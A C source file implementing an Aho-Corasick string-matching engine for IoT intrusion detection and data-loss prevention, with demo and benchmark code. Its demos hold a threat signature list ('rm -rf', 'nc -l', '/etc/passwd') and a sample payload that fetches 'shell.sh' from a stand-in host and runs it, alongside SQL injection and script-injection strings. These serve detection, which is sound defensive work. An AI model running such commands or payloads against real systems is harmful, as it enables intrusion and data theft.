/*
 * ============================================================
 * RACE — Real-time Aho-Corasick Engine for IoT/VWSN Security
 * ============================================================
 *
 * Author  : Dr. Mohammad Equebal Hussain
 * Thesis  : Network Security for Virtual Wireless Sensor Networks
 *           in Cloud Computing, SGVU, Jaipur (2018–2023)
 *
 * Reference:
 * Hussain, M.E. & Hussain, R. (2021). Real-Time Aho-Corasick
 * Implementation of String Matching Technique Suitable for Smart IoT.
 * SMART GENCON 2021. DOI: 10.1109/SMARTGENCON51891.2021.9645846
 *
 * Description:
 * A lightweight, multi-pattern string matching engine based on the
 * Aho-Corasick automaton, optimised for IoT/VWSN sensor payload
 * inspection. Suitable for intrusion detection, DLP, and
 * command-injection filtering in VWSN cloud gateways.
 *
 * Complexity:
 *   Build:  O(|P|) where |P| = total length of all patterns
 *   Search: O(|T| + z)  where |T| = text length, z = matches
 *
 * Compile: gcc -O2 -o race_engine race_engine.c
 * ============================================================
 */

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>

#define ALPHA_SIZE   128    /* ASCII printable range             */
#define MAX_STATES   2048   /* Maximum automaton states          */
#define MAX_PATTERNS 64     /* Maximum patterns in dictionary    */
#define MAX_PAT_LEN  128    /* Maximum individual pattern length */
#define MAX_TEXT_LEN 65536  /* Maximum IoT payload text length   */
#define FAIL         -1

/* ─── Automaton State ─────────────────────────────────── */
typedef struct {
    int next[ALPHA_SIZE];  /* Transition table                  */
    int fail;              /* Failure (fallback) link           */
    int output;            /* Index into output list (-1=none)  */
} State;

/* ─── Match Result ────────────────────────────────────── */
typedef struct {
    int position;          /* Position in text where match ends */
    int pattern_idx;       /* Which pattern matched             */
} Match;

/* ─── Engine Context ──────────────────────────────────── */
typedef struct {
    State  states[MAX_STATES];
    int    num_states;
    char   patterns[MAX_PATTERNS][MAX_PAT_LEN];
    int    num_patterns;
    Match  matches[MAX_TEXT_LEN];
    int    num_matches;
} RACEEngine;

/* ─── Initialize Engine ───────────────────────────────── */
void race_init(RACEEngine *engine) {
    engine->num_states   = 1;
    engine->num_patterns = 0;
    engine->num_matches  = 0;
    /* Root state: all transitions go to self (state 0) */
    for (int c = 0; c < ALPHA_SIZE; c++)
        engine->states[0].next[c] = 0;
    engine->states[0].fail   = 0;
    engine->states[0].output = FAIL;
}

/* ─── Add Pattern to Trie ─────────────────────────────── */
int race_add_pattern(RACEEngine *engine, const char *pattern) {
    if (engine->num_patterns >= MAX_PATTERNS) return -1;

    int pat_idx = engine->num_patterns;
    strncpy(engine->patterns[pat_idx], pattern, MAX_PAT_LEN - 1);
    engine->num_patterns++;

    /* Insert pattern into trie */
    int current = 0;
    for (int i = 0; pattern[i] != '\0'; i++) {
        unsigned char c = (unsigned char)pattern[i];
        if (c >= ALPHA_SIZE) continue;  /* skip non-ASCII */

        if (engine->states[current].next[c] == 0) {
            /* Create new state */
            int new_state = engine->num_states++;
            if (new_state >= MAX_STATES) return -2; /* overflow */
            for (int j = 0; j < ALPHA_SIZE; j++)
                engine->states[new_state].next[j] = 0;
            engine->states[new_state].fail   = 0;
            engine->states[new_state].output = FAIL;
            engine->states[current].next[c]  = new_state;
        }
        current = engine->states[current].next[c];
    }
    engine->states[current].output = pat_idx;
    return 0;
}

/* ─── Build Failure Links (BFS) ───────────────────────── */
void race_build(RACEEngine *engine) {
    int queue[MAX_STATES];
    int head = 0, tail = 0;

    /* Initialise depth-1 nodes: fail → root (0) */
    for (int c = 0; c < ALPHA_SIZE; c++) {
        int s = engine->states[0].next[c];
        if (s != 0) {
            engine->states[s].fail = 0;
            queue[tail++] = s;
        }
    }

    /* BFS to propagate failure links */
    while (head < tail) {
        int r = queue[head++];
        for (int c = 0; c < ALPHA_SIZE; c++) {
            int s = engine->states[r].next[c];
            if (s == 0) {
                /* No forward transition: redirect to failure path */
                engine->states[r].next[c] =
                    engine->states[engine->states[r].fail].next[c];
                continue;
            }
            queue[tail++] = s;
            /* Set failure link for s */
            int f = engine->states[r].fail;
            while (f != 0 && engine->states[f].next[c] == 0)
                f = engine->states[f].fail;
            engine->states[s].fail = engine->states[f].next[c];
            if (engine->states[s].fail == s)
                engine->states[s].fail = 0;
            /* Merge output from failure state */
            if (engine->states[engine->states[s].fail].output != FAIL &&
                engine->states[s].output == FAIL)
                engine->states[s].output =
                    engine->states[engine->states[s].fail].output;
        }
    }
}

/* ─── Search Text ─────────────────────────────────────── */
int race_search(RACEEngine *engine, const char *text) {
    engine->num_matches = 0;
    int current = 0;

    for (int i = 0; text[i] != '\0'; i++) {
        unsigned char c = (unsigned char)text[i];
        if (c >= ALPHA_SIZE) continue;
        current = engine->states[current].next[c];
        if (engine->states[current].output != FAIL) {
            if (engine->num_matches < MAX_TEXT_LEN) {
                engine->matches[engine->num_matches].position    = i;
                engine->matches[engine->num_matches].pattern_idx =
                    engine->states[current].output;
                engine->num_matches++;
            }
        }
    }
    return engine->num_matches;
}

/* ─── Benchmark ───────────────────────────────────────── */
static long elapsed_ms(struct timespec start, struct timespec end) {
    return (end.tv_sec  - start.tv_sec)  * 1000L +
           (end.tv_nsec - start.tv_nsec) / 1000000L;
}

int main(void) {
    printf("============================================================\n");
    printf(" RACE — Real-time Aho-Corasick Engine for IoT/VWSN Security\n");
    printf(" Dr. Mohammad Equebal Hussain | SGVU PhD Thesis 2018-2023  \n");
    printf("============================================================\n\n");

    /* ── DEMO 1: IoT Command Injection Detection ── */
    printf("─── Demo 1: IoT Command Injection Detection ───────────────\n");
    RACEEngine engine1;
    race_init(&engine1);

    /* Patterns: common IoT attack command strings */
    const char *threats[] = {
        "rm -rf",    "wget http", "chmod 777", "nc -l",
        "/etc/passwd", "cmd.exe",  "eval(",    "base64 -d",
        "UNION SELECT", "DROP TABLE", "exec(", "<script>"
    };
    int num_threats = 12;
    for (int i = 0; i < num_threats; i++)
        race_add_pattern(&engine1, threats[i]);

    race_build(&engine1);

    const char *payload =
        "GET /api/sensor?node=1 HTTP/1.1\n"
        "X-Cmd: wget http://malicious.io/shell.sh && chmod 777 shell.sh\n"
        "Cookie: session=abc; UNION SELECT * FROM users; DROP TABLE nodes;\n"
        "User-Agent: <script>alert(1)</script>";

    printf("Payload: \"%s\"\n\n", payload);
    int found = race_search(&engine1, payload);
    printf("Threats detected: %d\n", found);
    for (int i = 0; i < found; i++) {
        int pi = engine1.matches[i].position;
        int pp = engine1.matches[i].pattern_idx;
        printf("  [pos %3d] Pattern matched: \"%s\"\n", pi, engine1.patterns[pp]);
    }

    /* ── DEMO 2: Performance Benchmark ── */
    printf("\n─── Demo 2: Performance Benchmark (RACE vs Naive) ─────────\n");
    printf("Patterns: %d threat signatures | Payload size: variable\n\n", num_threats);

    /* Generate test text (simulate IoT MQTT stream) */
    char test_text[4096];
    int  tlen = 0;
    const char *safe_msg = "temperature=28.5,humidity=55.2,ir=0.42,node=5; ";
    while (tlen + strlen(safe_msg) < sizeof(test_text) - 100) {
        strcpy(test_text + tlen, safe_msg);
        tlen += strlen(safe_msg);
    }
    /* Inject one threat near the end */
    strcat(test_text, "UNION SELECT * FROM sensor_data;");

    printf("%-20s %8s %8s %8s %8s\n", "Iteration", "Text len", "Matches", "RACE(ms)", "Naive(ms)");
    printf("%-20s %8s %8s %8s %8s\n",
           "─────────────────", "────────", "───────", "────────", "─────────");

    struct timespec t1, t2;
    int total_race = 0, total_naive = 0;

    for (int iter = 1; iter <= 9; iter++) {
        /* RACE timing */
        clock_gettime(CLOCK_MONOTONIC, &t1);
        for (int rep = 0; rep < 1000; rep++)
            race_search(&engine1, test_text);
        clock_gettime(CLOCK_MONOTONIC, &t2);
        long race_ms = elapsed_ms(t1, t2);

        /* Naive timing (brute-force strstr per pattern) */
        clock_gettime(CLOCK_MONOTONIC, &t1);
        int naive_matches = 0;
        for (int rep = 0; rep < 1000; rep++) {
            for (int p = 0; p < num_threats; p++) {
                const char *pos = test_text;
                while ((pos = strstr(pos, threats[p])) != NULL) {
                    naive_matches++;
                    pos++;
                }
            }
        }
        clock_gettime(CLOCK_MONOTONIC, &t2);
        long naive_ms = elapsed_ms(t1, t2);

        total_race  += race_ms;
        total_naive += naive_ms;

        printf("%-20d %8zu %8d %8ld %9ld\n",
               iter, strlen(test_text), engine1.num_matches, race_ms, naive_ms);
    }

    printf("\n%-20s %8s %8s %8d %9d\n",
           "TOTAL (9 runs)",  "─────", "─────", total_race, total_naive);
    printf("\nSpeedup factor: %.1f× (RACE vs Naive for %d patterns)\n",
           (double)total_naive / total_race, num_threats);

    /* ── DEMO 3: DLP Pattern Detection ── */
    printf("\n─── Demo 3: DLP — Sensitive Data Pattern Detection ────────\n");
    RACEEngine engine2;
    race_init(&engine2);

    const char *dlp_keywords[] = {
        "credit card", "VISA", "CVV", "password", "SSN",
        "confidential", "private key", "api_key", "Authorization:"
    };
    for (int i = 0; i < 9; i++)
        race_add_pattern(&engine2, dlp_keywords[i]);
    race_build(&engine2);

    const char *dlp_payload =
        "POST /api/update HTTP/1.1\n"
        "Authorization: Bearer eyJhbGciOiJSUzI1NiJ9...\n"
        "Body: { \"user\": \"john\", \"password\": \"secret123\", "
        "\"credit card\": \"4111-1111-1111-1111\", \"CVV\": \"123\" }";

    printf("DLP Payload:\n%s\n\n", dlp_payload);
    int dlp_found = race_search(&engine2, dlp_payload);
    printf("Sensitive data indicators detected: %d\n", dlp_found);
    for (int i = 0; i < dlp_found; i++) {
        int pi = engine2.matches[i].pattern_idx;
        printf("  → \"%s\"\n", engine2.patterns[pi]);
    }

    printf("\n============================================================\n");
    printf(" RACE Engine: O(|T| + z) search | Single-pass streaming    \n");
    printf(" Suitable for: MQTT/CoAP payload inspection in VWSN clouds \n");
    printf("============================================================\n");
    return 0;
}
